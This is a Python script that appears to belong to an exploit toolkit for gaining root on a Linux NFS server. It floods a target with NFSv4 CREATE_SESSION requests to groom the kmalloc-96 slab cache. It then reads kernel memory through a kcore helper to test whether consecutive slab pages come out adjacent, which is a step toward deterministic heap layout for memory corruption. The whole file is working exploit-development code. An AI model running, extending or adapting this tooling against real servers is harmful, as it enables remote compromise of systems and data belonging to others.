#!/usr/bin/env python3
"""probe_adj2.py -- are two consecutive kmalloc-96 slab pages adjacent?

One CREATE_SESSION with 84 slots allocates 84 nfsd4_slot objects.  With the
kmalloc-96 cache exactly at a slab boundary (align96), those 84 allocations
need two fresh order-0 pages, back to back, inside ONE nfsd request with no
RPC in between.  The page delta between the two slab pages is therefore the
cleanest measurement of "two consecutive order-0 allocations in the server
context": +1 means the per-CPU page list is handing out a split block in
ascending order (the carve regime); anything else means the pcp/partial lists
dominate and deterministic adjacency is unreachable.

usage: sudo python3 probe_adj2.py [host] [port] [rounds]
"""
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

VSLOTS = 84
os.environ.setdefault("AIM_HOST", sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50")
os.environ.setdefault("AIM_PORT", sys.argv[2] if len(sys.argv) > 2 else "2049")
ROUNDS = int(sys.argv[3]) if len(sys.argv) > 3 else 6

import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import tail_emp as T                                             # noqa: E402
import probe_carve as PC                                         # noqa: E402
from kcore import KCore                                          # noqa: E402


def log(m=""):
    print(m, flush=True)


def main():
    kc = KCore()
    nf = T.RPC()
    clid = T.exchange_id(nf)
    carrier, _ = T.create_sess(nf, clid, 1)
    for i in range(8):
        T.seq(nf, carrier, i + 1, 0, 0)
    last = None
    hits = 0
    rows = []
    for k in range(ROUNDS):
        # kmalloc-96 to a boundary (allocates single-slot sessions)
        prev = PC.slabs("kmalloc-96")
        n = 0
        while n < 8000:
            T.create_sess(nf, clid, 1)
            n += 1
            if PC.slabs("kmalloc-96") > prev:
                break
        for _ in range(41):
            T.create_sess(nf, clid, 1)
        sid, mx = T.create_sess(nf, clid, VSLOTS)
        sess, _ = PC.find_session(kc, sid, last)
        if not sess:
            log("  [%d] session not found" % k)
            continue
        last = sess
        m = T.map_slots(kc, sess, VSLOTS)
        sp = {}
        for s in m:
            sp[s["page"]] = sp.get(s["page"], 0) + 1
        pages = sorted(sp)
        d = [(pages[i + 1] - pages[i]) // 0x1000 for i in range(len(pages) - 1)]
        log("  [%d] fill=%d nsp=%d pages=%s delta=%s sess=%#x"
            % (k, n, len(sp), " ".join("%#x(%d)" % (p, sp[p]) for p in pages),
               d, sess))
        rows.append(dict(nsp=len(sp), pages=["%#x" % p for p in pages], d=d))
        if d == [1]:
            hits += 1
    log("[=] rounds=%d exact(+1 with 42/42 split)=%d" % (len(rows), hits))
    return 0 if rows else 5


if __name__ == "__main__":
    sys.exit(main())
